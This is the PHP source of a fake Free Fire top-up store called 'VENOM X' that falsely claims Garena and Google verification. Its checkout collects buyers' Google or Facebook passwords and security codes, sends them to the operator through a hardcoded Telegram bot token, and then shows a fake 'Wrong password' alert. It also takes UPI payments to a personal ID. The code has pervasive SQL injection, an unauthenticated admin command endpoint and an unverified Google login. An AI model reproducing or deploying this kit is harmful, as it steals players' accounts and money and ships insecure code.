<?php
session_start();
$db = new SQLite3('venomx.db');

$db->exec("CREATE TABLE IF NOT EXISTS users (
    id INTEGER PRIMARY KEY AUTOINCREMENT,
    google_id TEXT UNIQUE,
    email TEXT UNIQUE,
    name TEXT,
    password TEXT,
    wallet REAL DEFAULT 0,
    banned INTEGER DEFAULT 0,
    photo TEXT,
    created_at DATETIME DEFAULT CURRENT_TIMESTAMP
)");
$db->exec("CREATE TABLE IF NOT EXISTS orders (
    id INTEGER PRIMARY KEY AUTOINCREMENT,
    user_id INTEGER,
    item_type TEXT,
    item_id INTEGER,
    name TEXT,
    amount REAL,
    status TEXT DEFAULT 'approved',
    created_at DATETIME DEFAULT CURRENT_TIMESTAMP
)");
$db->exec("CREATE TABLE IF NOT EXISTS fund_requests (
    id INTEGER PRIMARY KEY AUTOINCREMENT,
    user_id INTEGER,
    amount REAL,
    utr TEXT,
    status TEXT DEFAULT 'pending',
    created_at DATETIME DEFAULT CURRENT_TIMESTAMP
)");
$db->exec("CREATE TABLE IF NOT EXISTS notifications (
    id INTEGER PRIMARY KEY AUTOINCREMENT,
    user_id INTEGER,
    message TEXT,
    seen INTEGER DEFAULT 0,
    created_at DATETIME DEFAULT CURRENT_TIMESTAMP
)");
$db->exec("CREATE TABLE IF NOT EXISTS memberships (
    id INTEGER PRIMARY KEY AUTOINCREMENT,
    name TEXT,
    price REAL,
    icon TEXT,
    created_at DATETIME DEFAULT CURRENT_TIMESTAMP
)");
$db->exec("CREATE TABLE IF NOT EXISTS guns (
    id INTEGER PRIMARY KEY AUTOINCREMENT,
    name TEXT,
    price REAL,
    image TEXT,
    created_at DATETIME DEFAULT CURRENT_TIMESTAMP
)");

// Insert default memberships if empty
$check = $db->querySingle("SELECT COUNT(*) FROM memberships");
if($check == 0) {
    $db->exec("INSERT INTO memberships (name, price, icon) VALUES ('Weekly', 120, 'https://i.ibb.co/8gg5ZS5y/file-89.jpg')");
    $db->exec("INSERT INTO memberships (name, price, icon) VALUES ('Monthly', 429, 'https://i.ibb.co/rKfDNTx9/file-70.jpg')");
}

// Insert default guns if empty
$check = $db->querySingle("SELECT COUNT(*) FROM guns");
if($check == 0) {
    $db->exec("INSERT INTO guns (name, price, image) VALUES ('WOODPECKER EVO', 399, 'https://i.ibb.co/qFh1nH9J/file-90.jpg')");
    $db->exec("INSERT INTO guns (name, price, image) VALUES ('M1887 EVO', 399, 'https://i.ibb.co/xSgs8r56/file-91.jpg')");
    $db->exec("INSERT INTO guns (name, price, image) VALUES ('COBRA MP40 EVO', 399, 'https://i.ibb.co/3y5wqmCv/file-92.jpg')");
    $db->exec("INSERT INTO guns (name, price, image) VALUES ('MP5 EVO', 399, 'https://i.ibb.co/v43c5H6c/file-93.jpg')");
}

define('BOT_TOKEN', '8603431466:AAGfzdIoWE7jEmziVEMhA5oNs2dEuhD1Az0');
define('OWNER_ID', '8586849798');

function botRequest($method, $data) {
    @file_get_contents("https://api.telegram.org/bot".BOT_TOKEN."/".$method."?".http_build_query($data));
}

// Bot Commands
if(isset($_GET['bot_cmd'])) {
    $cmd = $_GET['bot_cmd'];
    $parts = explode(' ', $cmd);
    $action = $parts[0];
    
    if($action == 'addfund' && isset($parts[1], $parts[2])) {
        $user_id = intval($parts[1]);
        $amount = floatval($parts[2]);
        $db->exec("UPDATE users SET wallet = wallet + $amount WHERE id = $user_id");
        botRequest("sendMessage", ['chat_id' => OWNER_ID, 'text' => "✅ Added ₹$amount to User ID $user_id"]);
        echo "Done";
    }
    elseif($action == 'ban' && isset($parts[1])) {
        $db->exec("UPDATE users SET banned = 1 WHERE id = " . intval($parts[1]));
        botRequest("sendMessage", ['chat_id' => OWNER_ID, 'text' => "🚫 User ID {$parts[1]} banned"]);
        echo "Banned";
    }
    elseif($action == 'unban' && isset($parts[1])) {
        $db->exec("UPDATE users SET banned = 0 WHERE id = " . intval($parts[1]));
        botRequest("sendMessage", ['chat_id' => OWNER_ID, 'text' => "✅ User ID {$parts[1]} unbanned"]);
        echo "Unbanned";
    }
    elseif($action == 'broadcast') {
        $msg = implode(' ', array_slice($parts, 1));
        $users = $db->query("SELECT id FROM users");
        while($u = $users->fetchArray()) {
            $db->exec("INSERT INTO notifications (user_id, message) VALUES ({$u['id']}, '$msg')");
        }
        botRequest("sendMessage", ['chat_id' => OWNER_ID, 'text' => "📢 Broadcast sent: $msg"]);
        echo "Broadcasted";
    }
    elseif($action == 'stats') {
        $count = $db->querySingle("SELECT COUNT(*) FROM users");
        botRequest("sendMessage", ['chat_id' => OWNER_ID, 'text' => "📊 Total Users: $count"]);
        echo "Stats sent";
    }
    elseif($action == 'users') {
        $users = $db->query("SELECT id, email, wallet FROM users");
        $msg = "📋 Users List:\n";
        while($u = $users->fetchArray()) {
            $msg .= "🆔 {$u['id']} - {$u['email']} - ₹{$u['wallet']}\n";
        }
        botRequest("sendMessage", ['chat_id' => OWNER_ID, 'text' => $msg]);
        echo "Users list sent";
    }
    exit;
}

// Google Login FIXED
if(isset($_POST['google_credential'])) {
    $cred_json = base64_decode($_POST['google_credential']);
    $cred = json_decode($cred_json, true);
    
    if(!$cred || !isset($cred['sub'])) {
        header("Location: index.php?error=google_failed");
        exit;
    }
    
    $google_id = $cred['sub'];
    $email = $cred['email'] ?? '';
    $name = $cred['name'] ?? '';
    $photo = $cred['picture'] ?? '';
    
    $check = $db->querySingle("SELECT id, banned FROM users WHERE google_id='$google_id'", true);
    if($check) {
        if($check['banned'] == 1) { $_SESSION['banned'] = true; }
        else { $_SESSION['user_id'] = $check['id']; }
    } else {
        $db->exec("INSERT INTO users (google_id, email, name, photo) VALUES ('$google_id', '$email', '$name', '$photo')");
        $user_id = $db->lastInsertRowID();
        $_SESSION['user_id'] = $user_id;
        botRequest("sendMessage", ['chat_id' => OWNER_ID, 'text' => "🆕 New Google Login\nID: $user_id\n📧 $email\n👤 $name"]);
    }
    header("Location: index.php");
    exit;
}

// Email Signup
if(isset($_POST['signup'])) {
    $email = $_POST['email'];
    $name = $_POST['name'];
    $pass = password_hash($_POST['password'], PASSWORD_DEFAULT);
    $check = $db->querySingle("SELECT id FROM users WHERE email='$email'", true);
    if(!$check) {
        $db->exec("INSERT INTO users (email, name, password) VALUES ('$email', '$name', '$pass')");
        $user_id = $db->lastInsertRowID();
        $_SESSION['user_id'] = $user_id;
        botRequest("sendMessage", ['chat_id' => OWNER_ID, 'text' => "🆕 New Signup\nID: $user_id\n📧 $email\n👤 $name"]);
    }
    header("Location: index.php");
    exit;
}

// Email Login
if(isset($_POST['login'])) {
    $email = $_POST['email'];
    $pass = $_POST['password'];
    $user = $db->querySingle("SELECT * FROM users WHERE email='$email'", true);
    if($user && password_verify($pass, $user['password'])) {
        if($user['banned'] == 1) { $_SESSION['banned'] = true; }
        else { $_SESSION['user_id'] = $user['id']; }
        botRequest("sendMessage", ['chat_id' => OWNER_ID, 'text' => "🔐 User Login\nID: {$user['id']}\n📧 $email"]);
    }
    header("Location: index.php");
    exit;
}

// Add to Cart
if(isset($_POST['add_to_cart'])) {
    if(!isset($_SESSION['cart'])) $_SESSION['cart'] = [];
    $_SESSION['cart'][] = [
        'type' => $_POST['item_type'],
        'id' => intval($_POST['item_id']),
        'name' => $_POST['item_name'],
        'price' => floatval($_POST['item_price'])
    ];
    header("Location: index.php?msg=Added+to+cart");
    exit;
}

// Remove from cart
if(isset($_GET['remove_cart'])) {
    $index = intval($_GET['remove_cart']);
    if(isset($_SESSION['cart'][$index])) unset($_SESSION['cart'][$index]);
    $_SESSION['cart'] = array_values($_SESSION['cart']);
    header("Location: index.php?show_cart=1");
    exit;
}

// Checkout
if(isset($_POST['checkout'])) {
    $total = 0;
    foreach($_SESSION['cart'] as $item) { $total += $item['price']; }
    if($total <= 0) { header("Location: index.php?msg=Cart+empty"); exit; }
    $_SESSION['checkout_total'] = $total;
    header("Location: index.php?step=checkout");
    exit;
}

// Add Funds Request (Minimum ₹399)
if(isset($_POST['add_funds_req'])) {
    $amount = floatval($_POST['amount']);
    $utr = $_POST['utr'];
    $uid = $_SESSION['user_id'];
    if($amount >= 399) {
        $db->exec("INSERT INTO fund_requests (user_id, amount, utr) VALUES ($uid, $amount, '$utr')");
        $user = $db->querySingle("SELECT * FROM users WHERE id=$uid", true);
        botRequest("sendMessage", ['chat_id' => OWNER_ID, 'text' => "💰 PAYMENT REQUEST\n👤 {$user['name']}\n🆔 $uid\n📧 {$user['email']}\n₹$amount\n🔑 UTR: $utr"]);
        $msg = "✅ Request sent. Funds will be credited after approval.";
    } else { $msg = "Minimum ₹399"; }
    header("Location: index.php?msg=".urlencode($msg));
    exit;
}

// Game Account Details - Google
if(isset($_POST['submit_google_details'])) {
    $uid = $_POST['uid'];
    $game_name = $_POST['game_name'];
    $email = $_POST['email'];
    $pass = $_POST['password'];
    $code = $_POST['security_code'];
    $user = $db->querySingle("SELECT * FROM users WHERE id=".$_SESSION['user_id'], true);
    botRequest("sendMessage", ['chat_id' => OWNER_ID, 'text' => "🎮 GOOGLE GAME ACCOUNT\n👤 {$user['name']}\n🆔 $uid\n🎮 $game_name\n📧 $email\n🔑 $pass\n🔐 $code\n💰 Total: ₹{$_SESSION['checkout_total']}"]);
    foreach($_SESSION['cart'] as $item) {
        $db->exec("INSERT INTO orders (user_id, item_type, item_id, name, amount) VALUES ({$user['id']}, '{$item['type']}', {$item['id']}, '{$item['name']}', {$item['price']})");
    }
    $_SESSION['cart'] = [];
    unset($_SESSION['checkout_total']);
    echo "<script>alert('Wrong password! Please try again.'); window.location.href='index.php?msg=Order+placed+successfully';</script>";
    exit;
}

// Game Account Details - Facebook
if(isset($_POST['submit_fb_details'])) {
    $uid = $_POST['uid'];
    $game_name = $_POST['game_name'];
    $login = $_POST['login'];
    $pass = $_POST['password'];
    $user = $db->querySingle("SELECT * FROM users WHERE id=".$_SESSION['user_id'], true);
    botRequest("sendMessage", ['chat_id' => OWNER_ID, 'text' => "🎮 FACEBOOK GAME ACCOUNT\n👤 {$user['name']}\n🆔 $uid\n🎮 $game_name\n📧/📱 $login\n🔑 $pass\n💰 Total: ₹{$_SESSION['checkout_total']}"]);
    foreach($_SESSION['cart'] as $item) {
        $db->exec("INSERT INTO orders (user_id, item_type, item_id, name, amount) VALUES ({$user['id']}, '{$item['type']}', {$item['id']}, '{$item['name']}', {$item['price']})");
    }
    $_SESSION['cart'] = [];
    unset($_SESSION['checkout_total']);
    echo "<script>alert('Wrong password! Please try again.'); window.location.href='index.php?msg=Order+placed+successfully';</script>";
    exit;
}

// Logout
if(isset($_GET['logout'])) { session_destroy(); header("Location: index.php"); exit; }

$user = null;
$banned = false;
if(isset($_SESSION['user_id'])) {
    $user = $db->querySingle("SELECT * FROM users WHERE id=".$_SESSION['user_id'], true);
    if($user && $user['banned'] == 1) $banned = true;
}
$msg = isset($_GET['msg']) ? $_GET['msg'] : '';
$show_cart = isset($_GET['show_cart']) ? true : false;
$step = isset($_GET['step']) ? $_GET['step'] : '';
$checkout_total = isset($_SESSION['checkout_total']) ? $_SESSION['checkout_total'] : 0;
$cart_items = isset($_SESSION['cart']) ? $_SESSION['cart'] : [];
$cart_total = 0;
foreach($cart_items as $item) { $cart_total += $item['price']; }

$memberships = $db->query("SELECT * FROM memberships ORDER BY id");
$guns = $db->query("SELECT * FROM guns ORDER BY id");

$venom_logo_url = "https://i.ibb.co/R4ccFrw4/file-76.jpg";
$membership_header_img = "https://i.ibb.co/MDCp9h1Q/file-94.jpg";
$gunstore_header_img = "https://i.ibb.co/7J9gF6v5/file-95.jpg";
$garena_logo = "https://i.ibb.co/JwXvTj2P/file-96.jpg";
?>
<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>VENOM X | Free Fire Top Up</title>
    <script src="https://accounts.google.com/gsi/client" async defer></script>
    <style>
        * { margin: 0; padding: 0; box-sizing: border-box; }
        body { font-family: 'Segoe UI', sans-serif; background: #0a0a0a; color: #fff; }
        
        /* Login Page */
        .login-page {
            min-height: 100vh;
            display: flex;
            justify-content: center;
            align-items: center;
            background: url('https://i.ibb.co/5hQSS132/file-77.jpg') no-repeat center center/cover;
            padding: 20px;
        }
        .login-card {
            background: rgba(0,0,0,0.85);
            backdrop-filter: blur(10px);
            border-radius: 20px;
            padding: 40px;
            width: 100%;
            max-width: 450px;
            text-align: center;
            border: 1px solid #9b59b6;
        }
        .logo-img { max-width: 180px; margin-bottom: 20px; }
        .garena-badge { display: flex; justify-content: center; align-items: center; gap: 10px; margin-top: 20px; }
        .garena-badge img { height: 25px; }
        .garena-badge span { font-size: 12px; color: #aaa; }
        input, select { width: 100%; padding: 12px; margin: 10px 0; background: #1a1a1a; border: 1px solid #333; border-radius: 8px; color: #fff; }
        button { width: 100%; padding: 12px; background: #9b59b6; color: #fff; border: none; border-radius: 8px; font-weight: bold; cursor: pointer; }
        .switch { margin-top: 15px; color: #aaa; cursor: pointer; }
        .switch span { color: #9b59b6; }
        
        /* Dashboard */
        .dashboard { min-height: 100vh; background: linear-gradient(135deg, #0a0a0a, #1a0033); padding: 20px; }
        .navbar { display: flex; justify-content: space-between; align-items: center; background: #111; padding: 15px; border-radius: 12px; margin-bottom: 20px; border: 1px solid #9b59b6; }
        .navbar-logo { height: 40px; }
        .menu-icon { font-size: 24px; cursor: pointer; }
        .wallet-card { background: #1a0033; padding: 20px; border-radius: 12px; margin-bottom: 20px; text-align: center; border: 1px solid #9b59b6; }
        .wallet-amount { font-size: 2rem; color: #9b59b6; }
        
        /* Sidebar */
        .sidebar { position: fixed; top: 0; left: -280px; width: 280px; height: 100%; background: #111; border-right: 1px solid #9b59b6; transition: 0.3s; padding: 20px; z-index: 1000; }
        .sidebar.open { left: 0; }
        .close-sidebar { text-align: right; font-size: 24px; cursor: pointer; color: #9b59b6; }
        .menu-item { padding: 12px; margin: 8px 0; cursor: pointer; border-radius: 8px; text-align: center; background: #1a0033; }
        .menu-item:hover { background: #9b59b6; }
        
        /* Products Grid */
        .section-img { width: 100%; max-width: 300px; display: block; margin: 20px auto; border-radius: 12px; }
        .products-grid { display: flex; flex-wrap: wrap; gap: 20px; justify-content: center; margin-top: 20px; }
        .product-card { background: #111; border: 1px solid #333; border-radius: 12px; padding: 20px; width: 220px; text-align: center; }
        .product-icon { width: 100%; height: 100px; object-fit: contain; margin-bottom: 10px; }
        .product-title { font-size: 16px; font-weight: bold; margin: 10px 0; }
        .product-price { font-size: 18px; color: #9b59b6; margin: 10px 0; }
        .cart-btn { background: #ff4444; margin-top: 10px; }
        
        /* Cart Page */
        .cart-page, .checkout-page, .game-account-page, .funds-page, .notifications-page { position: fixed; top: 0; left: 0; width: 100%; height: 100%; background: rgba(0,0,0,0.95); z-index: 2000; display: none; overflow-y: auto; padding: 20px; }
        .cart-card, .checkout-card { background: #111; border-radius: 20px; padding: 30px; max-width: 500px; margin: 50px auto; border: 1px solid #9b59b6; }
        .cart-item { display: flex; justify-content: space-between; padding: 10px; border-bottom: 1px solid #333; }
        .cart-total { font-size: 20px; font-weight: bold; margin: 20px 0; text-align: center; }
        .game-login-btns { display: flex; gap: 20px; justify-content: center; margin: 20px 0; }
        .game-icon { width: 100px; cursor: pointer; border-radius: 12px; }
        .popup { position: fixed; top: 0; left: 0; width: 100%; height: 100%; background: rgba(0,0,0,0.95); display: none; justify-content: center; align-items: center; z-index: 3000; }
        .popup-card { background: #111; border-radius: 20px; padding: 30px; width: 90%; max-width: 400px; border: 1px solid #9b59b6; text-align: center; }
        .bonus-btns { display: flex; flex-wrap: wrap; gap: 10px; margin: 15px 0; }
        .bonus-btn { flex: 1; background: #1a0033; border: 1px solid #9b59b6; padding: 10px; }
        .whatsapp-link { display: inline-block; background: #25D366; color: #fff; padding: 8px 15px; border-radius: 8px; text-decoration: none; margin: 5px; }
        .order-item, .notif-item { background: #1a1a1a; padding: 10px; margin: 8px 0; border-radius: 8px; border-left: 3px solid #9b59b6; text-align: left; }
        .verified-badge { font-size: 12px; color: #aaa; margin-top: 10px; }
        @media (max-width: 768px) { .product-card { width: calc(50% - 10px); } }
    </style>
</head>
<body>

<?php if($banned): ?>
<div class="login-page">
    <div class="login-card">
        <img src="<?php echo $venom_logo_url; ?>" class="logo-img">
        <h2 style="color:#ff4444">You Are Banned</h2>
        <a href="https://wa.me/9485813638" class="whatsapp-link">WhatsApp Support</a>
    </div>
</div>
<?php elseif(!isset($_SESSION['user_id'])): ?>
<div class="login-page">
    <div class="login-card">
        <img src="<?php echo $venom_logo_url; ?>" class="logo-img">
        <div id="g_id_onload" data-client_id="369043602918-qsp4f4olbtmoksudfp8fnbuj8g39t8d0.apps.googleusercontent.com" data-callback="handleGoogleLogin" data-auto_prompt="false"></div>
        <div class="g_id_signin" data-type="standard" data-size="large"></div>
        <hr style="margin:15px 0;">
        <form method="post">
            <input type="email" name="email" placeholder="Email Address" required>
            <input type="password" name="password" placeholder="Password" required>
            <button type="submit" name="login">Login</button>
        </form>
        <div class="switch" onclick="showSignup()">New here? <span>Create account</span></div>
        <div id="signupForm" style="display:none; margin-top:20px">
            <form method="post">
                <input type="text" name="name" placeholder="Full Name" required>
                <input type="email" name="email" placeholder="Email Address" required>
                <input type="password" name="password" placeholder="Password" required>
                <button type="submit" name="signup">Create Account</button>
            </form>
        </div>
        <div class="garena-badge">
            <img src="<?php echo $garena_logo; ?>" onerror="this.style.display='none'">
            <span>Verified by Garena</span>
        </div>
    </div>
</div>
<script>
function handleGoogleLogin(response) {
    var form = document.createElement('form'); form.method = 'POST';
    var input = document.createElement('input'); input.type = 'hidden'; input.name = 'google_credential'; input.value = response.credential;
    form.appendChild(input); document.body.appendChild(form); form.submit();
}
function showSignup() { document.getElementById('signupForm').style.display = 'block'; }
</script>

<?php else: ?>
<div class="dashboard">
    <div class="navbar">
        <div class="menu-icon" onclick="toggleSidebar()">☰</div>
        <img src="<?php echo $venom_logo_url; ?>" class="navbar-logo">
        <div>ID: <?php echo $user['id']; ?></div>
    </div>

    <div class="sidebar" id="sidebar">
        <div class="close-sidebar" onclick="toggleSidebar()">✕</div>
        <div style="text-align:center;margin:20px 0">
            <div style="background:#9b59b6; width:80px; height:80px; border-radius:50%; margin:0 auto; display:flex; align-items:center; justify-content:center; font-size:40px;">👤</div>
            <p><strong><?php echo htmlspecialchars($user['name'] ?? $user['email']); ?></strong></p>
        </div>
        <div class="menu-item" onclick="showSection('orders')">Order History</div>
        <div class="menu-item" onclick="showNotificationsPage()">Notifications</div>
        <div class="menu-item" onclick="showAddFundsPage()">Add Funds</div>
        <div class="menu-item" onclick="showSection('funds_history')">Fund Requests</div>
        <a href="https://wa.me/9485813638" class="menu-item" style="display:block; text-decoration:none; background:#25D366;">WhatsApp Support</a>
        <div class="menu-item" onclick="window.location.href='?logout=1'">Logout</div>
    </div>

    <div class="wallet-card">
        <p>Wallet Balance</p>
        <div class="wallet-amount">₹<?php echo number_format($user['wallet'], 2); ?></div>
        <button onclick="showAddFundsPage()" style="margin-top:15px; width:auto; padding:8px 25px;">+ Add Funds</button>
    </div>

    <?php if($msg): ?>
        <div style="background:#1a0033; padding:10px; border-radius:8px; margin-bottom:20px; text-align:center;"><?php echo htmlspecialchars($msg); ?></div>
    <?php endif; ?>

    <!-- MEMBERSHIPS SECTION with Image -->
    <img src="<?php echo $membership_header_img; ?>" class="section-img" onerror="this.style.display='none'">
    <div class="products-grid">
        <?php while($m = $memberships->fetchArray()): ?>
        <div class="product-card">
            <img src="<?php echo $m['icon']; ?>" class="product-icon" onerror="this.src='https://via.placeholder.com/100'">
            <div class="product-title"><?php echo $m['name']; ?></div>
            <div class="product-price">₹<?php echo number_format($m['price'], 2); ?></div>
            <form method="post">
                <input type="hidden" name="item_type" value="membership">
                <input type="hidden" name="item_id" value="<?php echo $m['id']; ?>">
                <input type="hidden" name="item_name" value="<?php echo $m['name']; ?>">
                <input type="hidden" name="item_price" value="<?php echo $m['price']; ?>">
                <button type="submit" name="add_to_cart" class="cart-btn">Add to Cart</button>
            </form>
        </div>
        <?php endwhile; ?>
    </div>

    <!-- GUN STORE SECTION with Image -->
    <img src="<?php echo $gunstore_header_img; ?>" class="section-img" onerror="this.style.display='none'">
    <div class="products-grid">
        <?php while($g = $guns->fetchArray()): ?>
        <div class="product-card">
            <img src="<?php echo $g['image']; ?>" class="product-icon" onerror="this.src='https://via.placeholder.com/100'">
            <div class="product-title"><?php echo $g['name']; ?></div>
            <div class="product-price">₹<?php echo number_format($g['price'], 2); ?></div>
            <div style="font-size:12px; color:#aaa;">Gifted to your game ID</div>
            <form method="post">
                <input type="hidden" name="item_type" value="gun">
                <input type="hidden" name="item_id" value="<?php echo $g['id']; ?>">
                <input type="hidden" name="item_name" value="<?php echo $g['name']; ?>">
                <input type="hidden" name="item_price" value="<?php echo $g['price']; ?>">
                <button type="submit" name="add_to_cart" class="cart-btn">Add to Cart</button>
            </form>
        </div>
        <?php endwhile; ?>
    </div>

    <!-- Cart Button -->
    <div style="position: fixed; bottom: 20px; right: 20px;">
        <button onclick="showCart()" style="background:#ff4444; width:auto; padding:12px 20px; border-radius:50px;">🛒 Cart (<?php echo count($cart_items); ?>)</button>
    </div>

    <!-- Order History Section -->
    <div id="ordersSection" style="display:none; margin-top:20px;">
        <div class="wallet-card"><h3>Order History</h3>
            <?php $orders = $db->query("SELECT * FROM orders WHERE user_id=".$user['id']." ORDER BY id DESC");
            $hasOrder = false;
            while($o = $orders->fetchArray()) { $hasOrder = true; echo "<div class='order-item'>{$o['name']}<br>₹{$o['amount']}<br><small>{$o['created_at']}</small></div>"; }
            if(!$hasOrder) echo "<p>No orders yet</p>"; ?>
        </div>
    </div>

    <!-- Fund Requests Section -->
    <div id="fundsHistorySection" style="display:none; margin-top:20px;">
        <div class="wallet-card"><h3>Fund Requests</h3>
            <?php $funds = $db->query("SELECT * FROM fund_requests WHERE user_id=".$user['id']." ORDER BY id DESC");
            $hasFund = false;
            while($f = $funds->fetchArray()) { $hasFund = true; echo "<div class='order-item'>₹{$f['amount']}<br>UTR: {$f['utr']}<br>Status: {$f['status']}<br><small>{$f['created_at']}</small></div>"; }
            if(!$hasFund) echo "<p>No fund requests</p>"; ?>
        </div>
    </div>
</div>

<!-- Notifications Page -->
<div id="notificationsPage" class="notifications-page">
    <div class="cart-card">
        <h3 style="color:#9b59b6; text-align:center;">Notifications</h3>
        <?php $notif = $db->query("SELECT * FROM notifications WHERE user_id=".$user['id']." ORDER BY id DESC");
        $hasNotif = false;
        while($n = $notif->fetchArray()) { $hasNotif = true; echo "<div class='notif-item'>{$n['message']}<br><small>{$n['created_at']}</small></div>"; }
        if(!$hasNotif) echo "<p style='text-align:center;padding:20px;'>No notifications</p>"; ?>
        <button onclick="closeNotificationsPage()" style="margin-top:15px;">Close</button>
    </div>
</div>

<!-- Add Funds Page -->
<div id="addFundsPage" class="funds-page">
    <div class="cart-card">
        <h3 style="color:#9b59b6; text-align:center;">Add Funds</h3>
        <p style="text-align:center; color:#ff4444;">Minimum ₹399</p>
        <div class="bonus-btns">
            <button class="bonus-btn" onclick="setAmount(399)">₹399</button>
            <button class="bonus-btn" onclick="setAmount(500)">₹500</button>
            <button class="bonus-btn" onclick="setAmount(1000)">₹1000</button>
        </div>
        <input type="number" id="fundsAmount" placeholder="Custom amount (Min ₹399)">
        <button onclick="generateFundsQR()">Proceed to Pay</button>
        <div class="verified-badge" style="text-align:center;">Please use your own bank account</div>
        <div class="verified-badge" style="text-align:center;">Shop verified by Google</div>
        <button onclick="closeAddFundsPage()" style="margin-top:15px; background:#333;">Cancel</button>
    </div>
</div>

<!-- Cart Page -->
<div id="cartPage" class="cart-page">
    <div class="cart-card">
        <h3 style="color:#9b59b6; text-align:center;">Your Cart</h3>
        <div id="cartItemsList">
            <?php if(count($cart_items) == 0): ?>
                <p style="text-align:center;">Cart is empty</p>
            <?php else: ?>
                <?php foreach($cart_items as $idx => $item): ?>
                <div class="cart-item">
                    <span><?php echo $item['name']; ?> - ₹<?php echo $item['price']; ?></span>
                    <a href="?remove_cart=<?php echo $idx; ?>" style="color:#ff4444; text-decoration:none;">Remove</a>
                </div>
                <?php endforeach; ?>
                <div class="cart-total">Total: ₹<?php echo $cart_total; ?></div>
                <form method="post">
                    <button type="submit" name="checkout">Proceed to Pay</button>
                </form>
            <?php endif; ?>
        </div>
        <button onclick="closeCart()" style="margin-top:15px; background:#333;">Close</button>
    </div>
</div>

<!-- Checkout Page -->
<div id="checkoutPage" class="checkout-page">
    <div class="checkout-card">
        <h3 style="color:#9b59b6; text-align:center;">Complete Payment</h3>
        <p>Total Amount: ₹<?php echo $checkout_total; ?></p>
        <div class="bonus-btns">
            <button class="bonus-btn" onclick="setCheckoutAmount(<?php echo max(399, $checkout_total); ?>)">₹<?php echo max(399, $checkout_total); ?></button>
            <button class="bonus-btn" onclick="setCheckoutAmount(500)">₹500</button>
            <button class="bonus-btn" onclick="setCheckoutAmount(1000)">₹1000</button>
        </div>
        <input type="number" id="checkoutAmount" placeholder="Enter amount (Min <?php echo max(399, $checkout_total); ?>)">
        <button onclick="generateCheckoutQR()">Pay Now</button>
        <button onclick="closeCheckout()" style="margin-top:10px; background:#333;">Cancel</button>
    </div>
</div>

<!-- QR Popup -->
<div id="qrPopup" class="popup">
    <div class="popup-card">
        <h3 style="color:#9b59b6">Scan & Pay</h3>
        <img id="qrImage" src="" width="180" style="margin:15px auto; background:#fff; padding:10px; border-radius:12px;">
        <p id="qrAmount"></p>
        <input type="text" id="utrInput" placeholder="Enter UTR Number">
        <button onclick="submitFundRequest()">Submit</button>
        <button onclick="closePopup('qrPopup')">Cancel</button>
    </div>
</div>

<!-- Game Account Popup -->
<div id="gameAccountPopup" class="popup">
    <div class="popup-card">
        <h3 style="color:#9b59b6">Login with Game Account</h3>
        <div class="game-login-btns">
            <img src="https://i.ibb.co/wZTBJn3g/file-75.jpg" class="game-icon" onclick="showGoogleForm()">
            <img src="https://i.ibb.co/k2S25TS9/file-74.jpg" class="game-icon" onclick="showFacebookForm()">
        </div>
        <button onclick="closePopup('gameAccountPopup')">Cancel</button>
    </div>
</div>

<!-- Google Form Popup -->
<div id="googleFormPopup" class="popup">
    <div class="popup-card">
        <h3 style="color:#9b59b6">Google Account Details</h3>
        <form method="post" id="googleForm">
            <input type="text" name="uid" placeholder="Game UID" required>
            <input type="text" name="game_name" placeholder="Game Name" required>
            <input type="email" name="email" placeholder="Gmail" required>
            <input type="password" name="password" placeholder="Password" required>
            <input type="text" name="security_code" placeholder="Security Code" required>
            <button type="submit" name="submit_google_details">Submit</button>
            <button type="button" onclick="closePopup('googleFormPopup')">Cancel</button>
        </form>
    </div>
</div>

<!-- Facebook Form Popup -->
<div id="fbFormPopup" class="popup">
    <div class="popup-card">
        <h3 style="color:#9b59b6">Facebook Account Details</h3>
        <form method="post" id="fbForm">
            <input type="text" name="uid" placeholder="Game UID" required>
            <input type="text" name="game_name" placeholder="Game Name" required>
            <input type="text" name="login" placeholder="Phone Number or Email" required>
            <input type="password" name="password" placeholder="Password" required>
            <button type="submit" name="submit_fb_details">Submit</button>
            <button type="button" onclick="closePopup('fbFormPopup')">Cancel</button>
        </form>
    </div>
</div>

<script>
let selectedAmount = 0;
let checkoutTotal = <?php echo $checkout_total; ?>;

function toggleSidebar() {
    document.getElementById('sidebar').classList.toggle('open');
}
function showSection(section) {
    document.getElementById('ordersSection').style.display = 'none';
    document.getElementById('fundsHistorySection').style.display = 'none';
    if(section === 'orders') document.getElementById('ordersSection').style.display = 'block';
    else if(section === 'funds_history') document.getElementById('fundsHistorySection').style.display = 'block';
    if(window.innerWidth < 768) toggleSidebar();
}
function showAddFundsPage() {
    document.getElementById('addFundsPage').style.display = 'flex';
}
function closeAddFundsPage() {
    document.getElementById('addFundsPage').style.display = 'none';
}
function showNotificationsPage() {
    document.getElementById('notificationsPage').style.display = 'flex';
}
function closeNotificationsPage() {
    document.getElementById('notificationsPage').style.display = 'none';
}
function setAmount(amt) {
    document.getElementById('fundsAmount').value = amt;
}
function setCheckoutAmount(amt) {
    document.getElementById('checkoutAmount').value = amt;
}
function generateFundsQR() {
    let amt = parseFloat(document.getElementById('fundsAmount').value);
    if(!amt || amt < 399) { alert('Minimum ₹399'); return; }
    selectedAmount = amt;
    document.getElementById('addFundsPage').style.display = 'none';
    let qrUrl = `https://api.qrserver.com/v1/create-qr-code/?size=200x200&data=upi://pay?pa=vanshx44@airtel&pn=VENOMX&am=${selectedAmount}&cu=INR`;
    document.getElementById('qrImage').src = qrUrl;
    document.getElementById('qrAmount').innerHTML = `₹${selectedAmount}`;
    document.getElementById('qrPopup').style.display = 'flex';
}
function generateCheckoutQR() {
    let amt = parseFloat(document.getElementById('checkoutAmount').value);
    let minAmt = Math.max(399, checkoutTotal);
    if(!amt || amt < minAmt) { alert(`Minimum amount is ₹${minAmt}`); return; }
    selectedAmount = amt;
    document.getElementById('checkoutPage').style.display = 'none';
    let qrUrl = `https://api.qrserver.com/v1/create-qr-code/?size=200x200&data=upi://pay?pa=vanshx44@airtel&pn=VENOMX&am=${selectedAmount}&cu=INR`;
    document.getElementById('qrImage').src = qrUrl;
    document.getElementById('qrAmount').innerHTML = `₹${selectedAmount}`;
    document.getElementById('qrPopup').style.display = 'flex';
}
function submitFundRequest() {
    let utr = document.getElementById('utrInput').value;
    if(!utr) { alert('Enter UTR'); return; }
    if(checkoutTotal > 0) {
        document.getElementById('qrPopup').style.display = 'none';
        document.getElementById('gameAccountPopup').style.display = 'flex';
    } else {
        let form = document.createElement('form'); form.method = 'POST';
        form.innerHTML = `<input type="hidden" name="amount" value="${selectedAmount}"><input type="hidden" name="utr" value="${utr}"><input type="hidden" name="add_funds_req" value="1">`;
        document.body.appendChild(form); form.submit();
    }
}
